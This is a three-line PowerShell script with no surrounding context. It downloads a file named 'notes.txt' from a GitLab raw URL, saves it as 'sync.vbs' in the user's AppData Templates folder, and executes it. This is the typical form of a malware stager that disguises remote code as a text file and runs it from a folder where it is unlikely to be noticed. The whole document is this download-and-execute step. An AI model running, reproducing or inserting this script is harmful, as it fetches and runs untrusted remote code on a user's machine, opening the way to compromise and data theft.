$p = "$env:APPDATA\Microsoft\Windows\Templates\sync.vbs"
(New-Object Net.WebClient).DownloadFile('https://gitlab.com/wexo-notes/board/-/raw/main/notes.txt', $p)
ii $p
